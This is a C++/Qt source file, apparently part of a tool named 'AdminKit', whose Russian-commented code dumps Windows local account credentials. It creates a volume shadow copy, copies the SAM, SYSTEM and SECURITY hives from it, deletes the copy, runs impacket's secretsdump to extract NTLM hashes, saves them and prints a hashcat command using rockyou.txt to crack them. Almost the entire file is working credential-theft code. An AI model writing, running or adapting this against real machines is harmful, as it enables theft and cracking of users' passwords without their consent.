#include "samdump.h"

#include <QCoreApplication>
#include <QDateTime>
#include <QDir>
#include <QFile>
#include <QFileInfo>
#include <QProcess>
#include <QRegularExpression>
#include <QStandardPaths>
#include <QStringList>

#include <vector>

#include <windows.h>

namespace {

void writeText(const QString &path, const QByteArray &data)
{
    QFile f(path);
    if (f.open(QIODevice::WriteOnly | QIODevice::Truncate))
    {
        f.write(data);
        f.close();
    }
}

// Запуск консольной утилиты с захватом вывода (кодировка консоли -> UTF-8 не нужна,
// нам нужны только ASCII-пути и GUID-ы).
bool runTool(const QString &exe, const QStringList &args, QString &out, QString &err)
{
    QProcess p;
    p.setProgram(exe);
    p.setArguments(args);
    p.start();
    if (!p.waitForStarted(5000))
    {
        err = QStringLiteral("не запускается %1").arg(exe);
        return false;
    }
    if (!p.waitForFinished(120000))
    {
        p.kill();
        err = QStringLiteral("%1 не ответил за 120 с").arg(exe);
        return false;
    }
    out = QString::fromLocal8Bit(p.readAllStandardOutput());
    err = QString::fromLocal8Bit(p.readAllStandardError());
    return true;
}

QString findPython(QString *script)
{
    // 1) уже установленный интерпретатор рядом с профилем
    const QString local = qEnvironmentVariable("LOCALAPPDATA");
    if (!local.isEmpty())
    {
        QDir base(local + QStringLiteral("/Programs/Python"));
        for (const QString &v : base.entryList(QStringList() << QStringLiteral("Python3*"),
                                               QDir::Dirs, QDir::Name | QDir::Reversed))
        {
            const QString py = base.filePath(v + QStringLiteral("/python.exe"));
            const QString sd = base.filePath(v + QStringLiteral("/Scripts/secretsdump.py"));
            if (QFileInfo::exists(py) && QFileInfo::exists(sd))
            {
                *script = sd;
                return py;
            }
        }
    }

    // 2) из PATH
    const QString py = QStandardPaths::findExecutable(QStringLiteral("python"));
    if (!py.isEmpty())
    {
        const QString sd = QFileInfo(py).absolutePath() + QStringLiteral("/Scripts/secretsdump.py");
        if (QFileInfo::exists(sd))
        {
            *script = sd;
            return py;
        }
    }
    return QString();
}

QString shadowBase(const QString &vssOutput)
{
    static const QRegularExpression re(
        QStringLiteral(R"(\\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy\d+)"));
    const auto m = re.match(vssOutput);
    return m.hasMatch() ? m.captured(0) : QString();
}

QString shadowId(const QString &vssOutput)
{
    static const QRegularExpression re(
        QStringLiteral(R"(\{[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\})"));
    const auto m = re.match(vssOutput);
    return m.hasMatch() ? m.captured(0) : QString();
}

bool copyFromShadow(const QString &shadow, const QString &leaf, const QString &dest, QString *why)
{
    const std::wstring src = (shadow + QStringLiteral("\\Windows\\System32\\config\\") + leaf)
                                 .toStdWString();
    const std::wstring dst = dest.toStdWString();
    if (CopyFileW(src.c_str(), dst.c_str(), FALSE))
        return true;

    // SYSTEM часто читается только как SYSTEM, но обычно хватает и админского
    // доступа из теневой копии. Если нет — сообщаем код.
    *why = QStringLiteral("%1: ошибка %2").arg(leaf).arg(GetLastError());
    return false;
}

// Пути в выводе vssadmin и сами имена файлов — ASCII, остальное нам не нужно.
} // namespace

namespace SamDump {

bool elevated()
{
    HANDLE h = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &h))
        return false;

    // TokenElevation сам по себе врёт на restricted-токенах песочницы:
    // он говорит «elevated», хотя integrity остаётся LOW. Поэтому проверяем
    // ещё и уровень целостности — vssadmin требует настоящий HIGH.
    TOKEN_ELEVATION te{};
    DWORD sz = sizeof(te);
    const bool elev = GetTokenInformation(h, TokenElevation, &te, sz, &sz) &&
                      te.TokenIsElevated != 0;

    DWORD sz2 = 0;
    GetTokenInformation(h, TokenIntegrityLevel, nullptr, 0, &sz2);
    std::vector<BYTE> buf(sz2 ? sz2 : 0);
    bool high = false;
    if (sz2 && GetTokenInformation(h, TokenIntegrityLevel, buf.data(), sz2, &sz2))
    {
        auto *ml = reinterpret_cast<TOKEN_MANDATORY_LABEL *>(buf.data());
        high = *GetSidSubAuthority(ml->Label.Sid, 0) >= 0x4000;
    }

    CloseHandle(h);
    return elev && high;
}

QString defaultOutDir()
{
    const QString base = qEnvironmentVariable("LOCALAPPDATA");
    return (base.isEmpty() ? QDir::tempPath() : base) + QStringLiteral("/AdminKit/sam");
}

QString parseHashes(const QString &dumpOutput)
{
    // impacket печатает user:rid:lm:nt::: — берём только такие строки
    static const QRegularExpression re(
        QStringLiteral(R"(^\s*([^:\r\n]+):(\d+):([0-9a-fA-F]{32}):([0-9a-fA-F]{32}):::\s*$)"),
        QRegularExpression::MultilineOption);
    QStringList out;
    auto it = re.globalMatch(dumpOutput);
    while (it.hasNext())
    {
        const auto m = it.next();
        out << QStringLiteral("%1:%2:%3:%4:::")
                   .arg(m.captured(1), m.captured(2), m.captured(3), m.captured(4));
    }
    return out.join(QLatin1Char('\n'));
}

QString hashcatCommand(const QString &hashesFile)
{
    return QStringLiteral("hashcat -m 1000 -a 0 \"%1\" rockyou.txt --username")
        .arg(QDir::toNativeSeparators(hashesFile));
}

QString run(const QString &outDir, QString *error)
{
    // Каталог и маркер старта пишем до всех проверок: UI должен отличать
    // «повышенный даже не начал» от «начал и упал».
    QDir().mkpath(outDir);
    writeText(outDir + QStringLiteral("/started.txt"),
              QByteArray::number(QDateTime::currentMSecsSinceEpoch()));
    QFile::remove(outDir + QStringLiteral("/done.txt"));

    auto fail = [&](const QString &msg) {
        const QString text = QStringLiteral("[-] ") + msg;
        writeText(outDir + QStringLiteral("/report.txt"), text.toUtf8());
        writeText(outDir + QStringLiteral("/done.txt"), QByteArrayLiteral("1"));
        if (error)
            *error = msg;
        return QString();
    };

    if (!elevated())
        return fail(QStringLiteral("нужны права администратора: SAM доступен только SYSTEM.\n"
                                   "Нажми «Через UAC» или запусти AdminKit от админа."));

    const QString samPath = outDir + QStringLiteral("/SAM");
    const QString systemPath = outDir + QStringLiteral("/SYSTEM");
    const QString securityPath = outDir + QStringLiteral("/SECURITY");
    for (const QString &f : {samPath, systemPath, securityPath})
        QFile::remove(f);

    // 1. теневая копия
    const QString drive = QStringLiteral("C:");
    QString vssOut, vssErr;
    if (!runTool(QStringLiteral("vssadmin.exe"),
                 {QStringLiteral("create"), QStringLiteral("shadow"),
                  QStringLiteral("/for=") + drive},
                 vssOut, vssErr))
        return fail(QStringLiteral("vssadmin не запустился: %1").arg(vssErr));

    const QString shadow = shadowBase(vssOut);
    const QString id = shadowId(vssOut);
    if (shadow.isEmpty())
        return fail(QStringLiteral("vssadmin не создал теневую копию — процесс без HIGH-токена.\n"
                                   "Запусти AdminKit правым кликом → «Запуск от имени "
                                   "администратора» и повтори.\n\n%1")
                        .arg(vssOut.left(600)));

    // 2. копируем три улья
    QString why;
    const bool okSam = copyFromShadow(shadow, QStringLiteral("SAM"), samPath, &why);
    const bool okSys = copyFromShadow(shadow, QStringLiteral("SYSTEM"), systemPath, &why);
    const bool okSec = copyFromShadow(shadow, QStringLiteral("SECURITY"), securityPath, &why);

    // 3. сносим копию, чтобы не плодить их на диске
    if (!id.isEmpty())
    {
        QString d1, d2;
        runTool(QStringLiteral("vssadmin.exe"),
                {QStringLiteral("delete"), QStringLiteral("shadows"),
                 QStringLiteral("/shadow=") + id, QStringLiteral("/quiet")},
                d1, d2);
    }

    if (!okSam || !okSys)
        return fail(QStringLiteral("не скопировать ульи из теневой копии: %1").arg(why));

    // 4. расшифровка
    QString script;
    const QString py = findPython(&script);
    if (py.isEmpty())
        return fail(QStringLiteral("не нашёл python + impacket.\n"
                                   "Поставь: python -m pip install impacket"));

    QString dumpOut, dumpErr;
    QStringList args{script,
                     QStringLiteral("-sam"), samPath,
                     QStringLiteral("-system"), systemPath};
    if (okSec)
    {
        args << QStringLiteral("-security") << securityPath;
    }
    args << QStringLiteral("LOCAL");

    if (!runTool(py, args, dumpOut, dumpErr))
        return fail(QStringLiteral("secretsdump не запустился: %1").arg(dumpErr));

    const QString hashes = parseHashes(dumpOut);
    if (hashes.isEmpty())
        return fail(QStringLiteral("secretsdump не вернул ни одного хеша.\n%1\n%2")
                        .arg(dumpOut.left(800), dumpErr.left(400)));

    // 5. результат
    const QString hashesFile = outDir + QStringLiteral("/hashes.txt");
    QFile hf(hashesFile);
    if (hf.open(QIODevice::WriteOnly | QIODevice::Truncate))
    {
        hf.write(hashes.toUtf8());
        hf.write("\n");
        hf.close();
    }

    QString report;
    report += QStringLiteral("=== SAM: хеши локальных учёток ===\n");
    report += QStringLiteral("файл: %1\n\n").arg(QDir::toNativeSeparators(hashesFile));
    report += hashes;
    report += QStringLiteral("\n\n=== дальше ===\n");
    report += hashcatCommand(hashesFile);
    report += QStringLiteral("\n");

    QFile rf(outDir + QStringLiteral("/report.txt"));
    if (rf.open(QIODevice::WriteOnly | QIODevice::Truncate))
    {
        rf.write(report.toUtf8());
        rf.close();
    }
    writeText(outDir + QStringLiteral("/done.txt"), QByteArrayLiteral("0"));
    return report;
}

} // namespace SamDump
